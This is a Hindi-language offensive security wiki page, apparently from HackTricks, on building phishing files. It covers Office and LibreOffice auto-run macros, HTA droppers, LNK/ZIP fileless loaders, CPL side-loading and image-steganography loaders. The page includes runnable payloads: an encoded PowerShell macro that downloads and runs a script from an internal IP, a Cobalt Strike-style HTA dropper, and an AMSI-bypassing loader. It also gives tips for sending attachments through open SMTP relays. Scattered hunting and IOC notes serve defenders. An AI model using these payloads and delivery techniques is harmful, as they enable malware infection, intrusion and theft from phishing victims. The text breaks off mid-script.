# <span class="translation-source-anchor" id="phishing-files--documents"></span>फ़िशिंग फ़ाइलें और दस्तावेज़

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office दस्तावेज़

Microsoft Word किसी फ़ाइल को खोलने से पहले उसके डेटा का सत्यापन करता है। डेटा सत्यापन, OfficeOpenXML मानक के अनुसार डेटा संरचना की पहचान के रूप में किया जाता है। यदि डेटा संरचना की पहचान के दौरान कोई त्रुटि होती है, तो विश्लेषण की जा रही फ़ाइल नहीं खुलेगी।

आमतौर पर, मैक्रो वाली Word फ़ाइलों में `.docm` एक्सटेंशन होता है। हालाँकि, फ़ाइल एक्सटेंशन बदलकर फ़ाइल का नाम बदलना और फिर भी उसकी मैक्रो चलाने की क्षमता बनाए रखना संभव है।\
उदाहरण के लिए, RTF फ़ाइल डिज़ाइन के अनुसार मैक्रो का समर्थन नहीं करती, लेकिन RTF नाम वाली DOCM फ़ाइल को Microsoft Word संभाल सकता है और उसमें मैक्रो चलाए जा सकते हैं।\
Microsoft Office Suite के सभी सॉफ़्टवेयर (Excel, PowerPoint आदि) पर यही आंतरिक संरचनाएँ और प्रणालियाँ लागू होती हैं।

कुछ Office प्रोग्रामों में कौन-से एक्सटेंशन चलाए जाएँगे, यह जाँचने के लिए आप निम्नलिखित कमांड का उपयोग कर सकते हैं:

```bash
assoc | findstr /i "word excel powerp"
```

किसी रिमोट टेम्पलेट (फ़ाइल – विकल्प – ऐड-इन्स – प्रबंधित करें: टेम्पलेट – जाएँ) का संदर्भ देने वाली DOCX फ़ाइलें, जिसमें मैक्रो शामिल हों, मैक्रो को “चला” भी सकती हैं।

### <span class="translation-source-anchor" id="external-image-load"></span>बाहरी छवि लोड करना

यहाँ जाएँ: _सम्मिलित करें --> क्विक पार्ट्स --> फ़ील्ड_\
_**श्रेणियाँ**: लिंक और संदर्भ, **फ़ील्ड नाम**: includePicture, और **फ़ाइल नाम या URL**:_ http://<ip>/whatever

![Office दस्तावेज़ - बाहरी छवि लोड करना: यहाँ जाएँ: सम्मिलित करें -- क्विक पार्ट्स -- फ़ील्ड](<../../images/image (155).png>)

बनाने के बजाय प्राप्त दस्तावेज़ का विश्लेषण करने के लिए, [VBA मैक्रो विश्लेषण: जंक कोड और UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms) देखें।

### <span class="translation-source-anchor" id="macros-backdoor"></span>मैक्रो बैकडोर

दस्तावेज़ से मनमाना कोड चलाने के लिए मैक्रो का उपयोग करना संभव है।

#### <span class="translation-source-anchor" id="autoload-functions"></span>ऑटो-लोड फ़ंक्शन

वे जितने आम होंगे, AV द्वारा उनका पता लगाए जाने की संभावना उतनी ही अधिक होगी।

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>मैक्रो कोड के उदाहरण

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>सेल में पेलोड के अंशों वाला Excel `Workbook_Open`

एक `.xlsm` मैक्रो, एन्कोड किए गए निष्पादन योग्य को VBA स्रोत के बजाय वर्कशीट की कोशिकाओं में रख सकता है। रिपोर्ट किए गए उदाहरण में, `Workbook_Open` एक रूटीन को कॉल करता है, जो खाली कोशिका मिलने तक `Sheets("Sheet 1").Range("D11")` से नीचे की Base64 सामग्री को जोड़ता है, उसे डिकोड करता है, `%ProgramData%` के अंतर्गत लिखता है और उसे लॉन्च करता है। मैक्रो को सक्षम करना होगा या उसे स्वचालित रूप से चलने की अनुमति देनी होगी; अंश में केवल कोशिकाओं से पुनर्निर्माण दिखाया गया है, डिकोडिंग और फ़ाइल-लेखन वाले हेल्पर नहीं।<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

रिपोर्ट की गई रूटीन फ़ाइल को केवल तभी लिखती और लॉन्च करती है, जब `Dir(payload) = ""` हो। अगर वह पाथ पहले से मौजूद है, तो बाद में फ़ाइल खोलने पर यह दोनों कार्रवाइयाँ छोड़ देती है।<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>मेटाडेटा मैन्युअल रूप से हटाएँ

**फ़ाइल > जानकारी > दस्तावेज़ का निरीक्षण करें > दस्तावेज़ का निरीक्षण करें** पर जाएँ; इससे दस्तावेज़ निरीक्षक खुल जाएगा। **निरीक्षण करें** पर क्लिक करें और फिर **दस्तावेज़ गुण और व्यक्तिगत जानकारी** के आगे **सभी हटाएँ** पर क्लिक करें।

#### <span class="translation-source-anchor" id="doc-extension"></span>Doc एक्सटेंशन

काम पूरा होने पर, **इस प्रकार सहेजें** ड्रॉपडाउन चुनें और फ़ॉर्मैट को **`.docx`** से **Word 97-2003 `.doc`** में बदलें।\
ऐसा इसलिए करें क्योंकि आप **`.docx` फ़ाइलों में मैक्रो सहेज नहीं सकते** और मैक्रो-सक्षम **`.docm`** एक्सटेंशन को लेकर **बदनामी** **है** (उदाहरण के लिए, थंबनेल आइकन में एक बड़ा `!` होता है और कुछ वेब/ईमेल गेटवे इन्हें पूरी तरह ब्लॉक कर देते हैं)। इसलिए, **पुराना `.doc` एक्सटेंशन सबसे अच्छा समझौता है**।

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>दुर्भावनापूर्ण मैक्रो जनरेटर

- मैकओएस
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**मिथिक मैक्रो जनरेटर**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODT ऑटो-रन मैक्रो (Basic)

LibreOffice Writer दस्तावेज़ों में Basic मैक्रो एम्बेड किए जा सकते हैं और मैक्रो को **Open Document** इवेंट से जोड़कर फ़ाइल खुलने पर उन्हें अपने-आप चलाया जा सकता है (Tools → Customize → Events → Open Document → Macro…)।<sup>[[1]](#references)</sup> एक साधारण रिवर्स शेल मैक्रो ऐसा दिखता है:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

स्ट्रिंग के भीतर दोहरे उद्धरण चिह्न (`""`) पर ध्यान दें – LibreOffice Basic इनका उपयोग शाब्दिक उद्धरण चिह्नों को एस्केप करने के लिए करता है, इसलिए `...==""")` पर समाप्त होने वाले पेलोड में अंदर का कमांड और Shell आर्ग्युमेंट, दोनों संतुलित रहते हैं।

भेजने के सुझाव:

- `.odt` के रूप में सहेजें और मैक्रो को दस्तावेज़ इवेंट से जोड़ें, ताकि फ़ाइल खुलते ही वह चल जाए।
- `swaks` से ईमेल भेजते समय `--attach @resume.odt` का उपयोग करें (फ़ाइल के बाइट्स अटैचमेंट के रूप में भेजने के लिए `@` आवश्यक है, फ़ाइलनाम स्ट्रिंग नहीं)। यह तब बेहद ज़रूरी है जब ऐसे SMTP सर्वर का दुरुपयोग किया जा रहा हो जो बिना सत्यापन के मनमाने `RCPT TO` प्राप्तकर्ताओं को स्वीकार करते हैं।

## <span class="translation-source-anchor" id="hta-files"></span>HTA फ़ाइलें

HTA एक Windows प्रोग्राम है जो **HTML और स्क्रिप्टिंग भाषाओं (जैसे VBScript और JScript) को मिलाता है**। यह यूज़र इंटरफ़ेस बनाता है और ब्राउज़र के सुरक्षा मॉडल की पाबंदियों के बिना, एक "पूरी तरह विश्वसनीय" एप्लिकेशन के रूप में चलता है।

HTA को **`mshta.exe`** का उपयोग करके चलाया जाता है, जो आमतौर पर **Internet Explorer** के साथ **इंस्टॉल** होता है; इसलिए **`mshta`, IE पर निर्भर है**। इसलिए, यदि इसे अनइंस्टॉल कर दिया गया है, तो HTA नहीं चलेंगे।

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>HTML ईमेल में नकली अटैचमेंट कार्ड

HTML ईमेल में वास्तविक अटैचमेंट भेजने के बजाय, किसी प्रदाता के मूल अटैचमेंट-पूर्वावलोकन कार्ड की नकल की जा सकती है। Talos ने Gmail कार्ड का ऐसा पुनर्निर्माण देखा, जो Base64-एन्कोड किए गए चार इनलाइन PNG MIME भागों से बना था। पूरा दृश्य नियंत्रण एक ही एंकर में लपेटा गया था, और `?m=<target-id>` में प्राप्तकर्ता का मान प्रति-प्राप्तकर्ता ट्रैकिंग सक्षम करता था। लिंक की शुरुआत `//` से होती थी, न कि `http://` या `https://` से; ब्राउज़र इस प्रोटोकॉल-सापेक्ष रूप को हल कर लेते हैं, लेकिन केवल पूरी तरह निर्दिष्ट URL से मेल खाने वाले URL एक्सट्रैक्टर इसे चूक सकते हैं।<sup>[[11]](#references)</sup>

विश्लेषण के दौरान, रेंडर की गई अटैचमेंट सूची पर भरोसा करने के बजाय कच्चे MIME की जाँच करें। पता लगाएँ कि इनलाइन इमेज भाग मिलकर दृश्य कार्ड कैसे बनाते हैं, उसे घेरने वाले एंकर की पहचान करें, और URL निकालने से पहले प्रोटोकॉल-सापेक्ष `href` मानों को सामान्यीकृत करें।<sup>[[11]](#references)</sup>

एनवेलप/हेडर प्रेषक की नक़ल और DMARC संरेखण परीक्षण के लिए, [SMTP मेल स्पूफिंग के प्रतिकार](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender) देखें।

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>NTLM प्रमाणीकरण को बाध्य करना

**दूर से NTLM प्रमाणीकरण को बाध्य** करने के कई तरीके हैं। उदाहरण के लिए, आप ऐसे ईमेल या HTML में **अदृश्य छवियाँ** जोड़ सकते हैं जिन्हें उपयोगकर्ता खोलेगा (HTTP MitM भी?)। या पीड़ित को उन **फ़ाइलों का पता** भेजें जो **ट्रिगर** करेंगी **प्रमाणीकरण** , केवल **फ़ोल्डर खोलने पर।**

**इन विचारों और अन्य सुझावों को इन पृष्ठों पर देखें:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM रिले

यह न भूलें कि आप केवल हैश या प्रमाणीकरण चुरा ही नहीं सकते, बल्कि **NTLM रिले हमले भी कर सकते हैं**:

- [**NTLM रिले हमले**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (प्रमाणपत्रों के लिए NTLM रिले)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>`ftp.exe` के लिए LNK द्वारा स्थानीय कमांड स्टेजिंग

एक शॉर्टकट, छवि एक्सटेंशन से छिपाई गई टेक्स्ट कमांड फ़ाइल के साथ `ftp.exe -s:icon.ico` शुरू कर सकता है।<sup>[[12]](#references)</sup> `-s:` विकल्प स्थानीय FTP कमांड पढ़ता है; Windows 8 और उसके बाद के संस्करणों में, उस फ़ाइल को UTF-8 में एन्कोड किया होना चाहिए।<sup>[[13]](#references)</sup> `!` से शुरू होने वाली पंक्ति, `cmd /c` के ज़रिए स्थानीय कमांड चलाती है, और उस कमांड को FTP सर्वर पर नहीं भेजती। इस स्थानीय निष्पादन के लिए FTP कनेक्शन आवश्यक नहीं है।<sup>[[14]](#references)</sup> रिपोर्ट की गई श्रृंखला में, FTP स्क्रिप्ट दूसरी कमांड फ़ाइल तक पहुँची। पूरी `!` पंक्ति मायने रखती है: केवल `!more res.ico` फ़ाइल दिखाता है, जबकि पाइप को `cmd` पर भेजने से उसकी सामग्री निष्पादित होती है।<sup>[[12]](#references)[[14]](#references)</sup>

इसी श्रृंखला में हर अपडेट के लिए नया निष्पादन योग्य प्रोग्राम इंस्टॉल करने के बजाय, लिखने योग्य कमांड फ़ाइल को फिर से पढ़ने के लिए आवर्ती कार्य का उपयोग किया गया। कार्य की कार्रवाई `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd` थी; फ़ाइल में एक कमांड थी जो चलाए जाने पर निर्देश प्राप्त करती थी। इससे जुड़े एक अन्य रूप में, निर्धारित समय पर चलने से पहले बदली हुई कमांड फ़ाइल डाउनलोड की गई। कार्य शुरू होने पर फ़ाइल मौजूद और पढ़ने योग्य होनी चाहिए; `conhost` कार्य को उसके कॉन्फ़िगर किए गए उपयोगकर्ता टोकन से अधिक विशेषाधिकार नहीं देता।<sup>[[12]](#references)</sup> कार्य की कार्यप्रणाली के लिए [निर्धारित-कार्य निष्पादन](../../windows-hardening/lateral-movement/atexec.md) देखें।

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>छिपे हुए MSI और भ्रामक दस्तावेज़ वाला VHDX शॉर्टकट

माउंट किया गया VHDX, एक दिखाई देने वाला LNK दिखा सकता है, जबकि उसी वॉल्यूम में MSI और भ्रामक स्प्रेडशीट छिपी रहती है। रिपोर्ट की गई श्रृंखला में, LNK ने `cmd.exe /c Visa_Details.msi & Attachment-2.xls` का उपयोग किया। `&` विभाजक इंस्टॉलर कमांड विफल होने पर भी भ्रामक दस्तावेज़ खोलता है; दस्तावेज़ का खुलना सफल इंस्टॉलेशन का प्रमाण नहीं है। यह [MSI कस्टम-एक्शन निष्पादन](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md) का एक डिलीवरी रूप है, अपने आप में MSI विशेषाधिकार-वृद्धि नहीं।<sup>[[12]](#references)</sup>

इस MSI के लिए, `CustomAction.Type` **194** में `Binary` तालिका (**2**) में संग्रहीत EXE को रिटर्न कोड की अनदेखी (**64**) और असिंक्रोनस (**128**) फ़्लैग के साथ जोड़ा गया है। **64 + 128** के संयोजन का अर्थ है कि Windows Installer, EXE के पूरा होने की प्रतीक्षा नहीं करता; केवल 128 फ़्लैग होने पर यह अनुक्रम के अंत में प्रतीक्षा करता।<sup>[[15]](#references)[[16]](#references)</sup> इस कार्रवाई के `Source` की तुलना `Binary` तालिका से करें और उस एम्बेड किए गए EXE को निष्पादन का श्रेय देने से पहले `InstallExecuteSequence` में इसकी स्थिति जाँचें। उस एम्बेड किए गए EXE को निष्पादन का श्रेय देने से पहले।<sup>[[12]](#references)[[15]](#references)</sup> [WebDAV UNC पथ से दूरस्थ MSI डिलीवर किया जा सकता है](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), लेकिन यह प्रवेश का एक अलग बिंदु है।

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK लोडर + ZIP में एम्बेड किए गए पेलोड (फ़ाइलरहित श्रृंखला)

बेहद प्रभावी अभियान ऐसी ZIP फ़ाइल भेजते हैं जिसमें दो वैध दिखने वाले भ्रामक दस्तावेज़ (PDF/DOCX) और एक दुर्भावनापूर्ण .lnk होता है। चाल यह है कि वास्तविक PowerShell लोडर ZIP के कच्चे बाइट्स में एक विशिष्ट मार्कर के बाद संग्रहीत होता है, और .lnk उसे निकालकर पूरी तरह मेमोरी में चलाता है।<sup>[[2]](#references)</sup>

.lnk PowerShell वन-लाइनर द्वारा लागू किया जाने वाला सामान्य प्रवाह:

1) आम पथों में मूल ZIP ढूँढ़ें: Desktop, Downloads, Documents, %TEMP%, %ProgramData%, और मौजूदा कार्यशील डायरेक्टरी का पैरेंट।
2) ZIP बाइट्स पढ़ें और हार्डकोडेड मार्कर (जैसे, xFIQCV) ढूँढ़ें। मार्कर के बाद का सब कुछ एम्बेड किया गया PowerShell पेलोड है।
3) ZIP को %ProgramData% में कॉपी करें, वहीं एक्सट्रैक्ट करें, और वैध दिखने के लिए भ्रामक .docx खोलें।
4) वर्तमान प्रक्रिया के लिए AMSI को बायपास करें: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) अगले चरण को डीऑब्फ़स्केट करें (जैसे, सभी # अक्षर हटाएँ) और उसे मेमोरी में चलाएँ।

एम्बेड किए गए चरण को निकालकर चलाने के लिए PowerShell का उदाहरणात्मक ढाँचा:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

टिप्पणियाँ
- डिलीवरी में अक्सर प्रतिष्ठित PaaS सबडोमेन (जैसे, *.herokuapp.com) का दुरुपयोग किया जाता है और पेलोड पर शर्तें लगाई जा सकती हैं (IP/UA के आधार पर सुरक्षित ZIP फ़ाइलें भेजना)।
- अगला चरण अक्सर base64/XOR शेलकोड को डिक्रिप्ट करता है और डिस्क पर निशान कम करने के लिए Reflection.Emit + VirtualAlloc के ज़रिए उसे चलाता है।

इसी श्रृंखला में इस्तेमाल की गई पर्सिस्टेंस
- Microsoft Web Browser कंट्रोल की COM TypeLib हाइजैकिंग, ताकि IE/Explorer या इसे एम्बेड करने वाला कोई भी ऐप पेलोड को अपने-आप फिर से लॉन्च करे।<sup>[[2]](#references)[[4]](#references)</sup> विवरण और सीधे इस्तेमाल किए जा सकने वाले कमांड यहाँ देखें:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- ऐसी ZIP फ़ाइलें जिनके आर्काइव डेटा के अंत में ASCII मार्कर स्ट्रिंग (जैसे, xFIQCV) जोड़ी गई हो।
- .lnk जो ZIP ढूँढ़ने के लिए पैरेंट/उपयोगकर्ता फ़ोल्डरों की सूची देखता है और एक भ्रामक दस्तावेज़ खोलता है।
- `[System.Management.Automation.AmsiUtils]::amsiInitFailed` के ज़रिए AMSI से छेड़छाड़।
- लंबे समय तक चलने वाले व्यावसायिक ईमेल थ्रेड, जिनका अंत विश्वसनीय PaaS डोमेन पर होस्ट किए गए लिंक से होता है।

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>पहले LNK भ्रामक दस्तावेज़ दिखाकर स्टेजिंग → निर्धारित कार्य के ज़रिए पर्सिस्टेंस → विश्वसनीय CPL साइड-लोडिंग

एक और बार-बार दिखने वाला पैटर्न है **दस्तावेज़ का रूप धरने वाला `.lnk`** , जो पृष्ठभूमि में असली श्रृंखला को स्टेज करते हुए तुरंत एक सुरक्षित दिखने वाला लालच-दस्तावेज़ खोलता है।<sup>[[3]](#references)</sup>

देखा गया वर्कफ़्लो:
1. शॉर्टकट **PDF का रूप धरता है** और एक अस्पष्ट PowerShell डाउनलोडर चलाने के लिए `conhost.exe` या ऐसे ही किसी प्रॉक्सी का इस्तेमाल करता है।
2. PowerShell स्पष्ट टोकन (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`) को खंडित करता है, इसलिए `iwr`, `gci`, `ren`, `cpi` या `schtasks` खोजने वाले सरल डिटेक्शन इस कमांड को पकड़ नहीं पाते।
3. स्टेजर पहले **भ्रामक दस्तावेज़ डाउनलोड करता है**, उसे पीड़ित के लिए खोलता है, और फिर पृष्ठभूमि में दुर्भावनापूर्ण फ़ाइलों को दोबारा तैयार करता है।
4. पेलोड को **नकली एक्सटेंशन** के साथ लिखा जा सकता है और फिर भराव वर्ण हटाकर उनका नाम बदला जा सकता है, जिससे स्पष्ट `.exe` / `.cpl` आर्टिफ़ैक्ट सामने आने में देर होती है।
5. **मिनट-आधारित शेड्यूल्ड टास्क** के ज़रिए पर्सिस्टेंस स्थापित किया जाता है, जो उपयोगकर्ता द्वारा लिखे जा सकने वाले पथ से एक विश्वसनीय होस्ट बाइनरी लॉन्च करता है।

इस पैटर्न से जुड़े न्यूनतम हंटिंग संकेत:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

पहचानने योग्य एक उपयोगी स्टेजिंग लेआउट यह है:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` या `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>दूसरा चरण छिपा हुआ क्यों है

Rapid7 के केस स्टडी में, शेड्यूल्ड टास्क बार-बार `C:\Users\Public\` से **`Fondue.exe`** लॉन्च करता था। क्योंकि **`APPWIZ.cpl`** को उसके बगल में रखा गया था और वह **`RunFODW`** एक्सपोर्ट करता था, इसलिए विश्वसनीय Microsoft बाइनरी ने वैध सिस्टम कॉपी के बजाय हमलावर का CPL साइड-लोड किया।

इसके बाद CPL:
- `C:\Windows\Tasks\editor.dat` से एक **AES-256-CBC** ब्लॉब पढ़ता है
- इसे **Windows CNG / `bcrypt.dll`** के ज़रिए डिक्रिप्ट करता है
- एक्ज़ीक्यूटेबल मेमोरी आवंटित करता है और डिक्रिप्ट किए गए शेलकोड की कॉपी बनाता है
- शेलकोड पॉइंटर को **`EnumUILanguagesW`** के कॉलबैक के रूप में पास करके इसे अप्रत्यक्ष रूप से एक्ज़ीक्यूट करता है

इस आख़िरी चरण को अलग से हंट करना उपयोगी है: मैलवेयर अक्सर सीधे `((void(*)())buf)()` जंप से बचता है और इसके बजाय एक **वैध कॉलबैक लेने वाले WinAPI** का दुरुपयोग करके एक्ज़ीक्यूशन आगे बढ़ाता है।

इस अभियान में डिक्रिप्ट किया गया पेलोड **Donut** शेलकोड था, जिसने फिर अंतिम PE को पूरी तरह मेमोरी में मैप किया और एक्ज़ीक्यूशन सौंपने से पहले मौजूदा प्रोसेस में **AMSI/WLDP/ETW** को पैच किया। साइड-लोडिंग और मेमोरी में मौजूद पोस्ट-प्रोसेसिंग पर विस्तृत टिप्पणियों के लिए देखें:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

व्यावहारिक हंटिंग संकेत:
- `.lnk` से `powershell.exe` या `conhost.exe` लॉन्च होना, जिसके बाद एक दिखावटी दस्तावेज़ दिखाई दे।
- **`C:\Users\Public\`** पर थोड़े समय के लिए डाउनलोड, जिसके तुरंत बाद बेतुके एक्सटेंशन से नाम बदले जाते हैं।
- **उपयोगकर्ता द्वारा लिखे जा सकने वाले डायरेक्टरी** से एक्ज़ीक्यूट होने वाले, `GoogleErrorReport` जैसे साधारण नाम वाले शेड्यूल्ड टास्क।
- विश्वसनीय बाइनरी द्वारा उसी गैर-सिस्टम डायरेक्टरी से **`.cpl` / `.dll`** फ़ाइलें लोड करना।
- **`C:\Windows\Tasks\`** के अंतर्गत लिखे गए Base64 टेक्स्ट ब्लॉब, जिन्हें बाद में साइड-लोड किया गया मॉड्यूल पढ़ता है।

स्थानीय CPL साइड-लोडिंग के बजाय सीधे रिमोट एप्लेट लोड करने के लिए, [WebDAV पर कंट्रोल पैनल एप्लेट](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav) देखें।

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>छवियों में स्टेगैनोग्राफ़ी से सीमांकित पेलोड (PowerShell स्टेजर)

हाल की लोडर चेन एक अस्पष्ट JavaScript/VBS देती हैं, जो Base64 PowerShell स्टेजर को डिकोड करके चलाता है। वह स्टेजर एक छवि (अक्सर GIF) डाउनलोड करता है, जिसमें विशिष्ट आरंभ/समाप्ति मार्करों के बीच सादे टेक्स्ट के रूप में छिपी Base64-एन्कोडेड .NET DLL होती है। स्क्रिप्ट इन सीमांककों को खोजती है (वास्तविक मामलों में देखे गए उदाहरण: «<<sudo_png>> … <<sudo_odt>>>»), इनके बीच का पाठ निकालती है, उसे Base64 से बाइट्स में डिकोड करती है, असेंबली को मेमोरी में लोड करती है और C2 URL के साथ एक ज्ञात एंट्री मेथड को कॉल करती है।<sup>[[5]](#references)</sup>

वर्कफ़्लो
- चरण 1: आर्काइव की गई JS/VBS ड्रॉपर → एम्बेडेड Base64 को डिकोड करती है → -nop -w hidden -ep bypass के साथ PowerShell स्टेजर लॉन्च करती है।
- चरण 2: PowerShell स्टेजर → छवि डाउनलोड करता है, मार्कर-सीमांकित Base64 निकालता है, .NET DLL को मेमोरी में लोड करता है और C2 URL तथा विकल्प पास करके उसका मेथड कॉल करता है (उदाहरण के लिए, VAI)।
- चरण 3: लोडर अंतिम पेलोड प्राप्त करता है और आम तौर पर उसे किसी विश्वसनीय बाइनरी (अक्सर MSBuild.exe) में प्रोसेस होलिंग के ज़रिए इंजेक्ट करता है।<sup>[[7]](#references)[[8]](#references)</sup> प्रोसेस होलिंग और विश्वसनीय यूटिलिटी प्रॉक्सी निष्पादन के बारे में यहाँ और जानें:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

छवि से DLL निकालने और .NET मेथड को मेमोरी में कॉल करने का PowerShell उदाहरण:

<details>
<summary>PowerShell स्टेगो पेलोड एक्सट्रैक्टर और लोडर</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
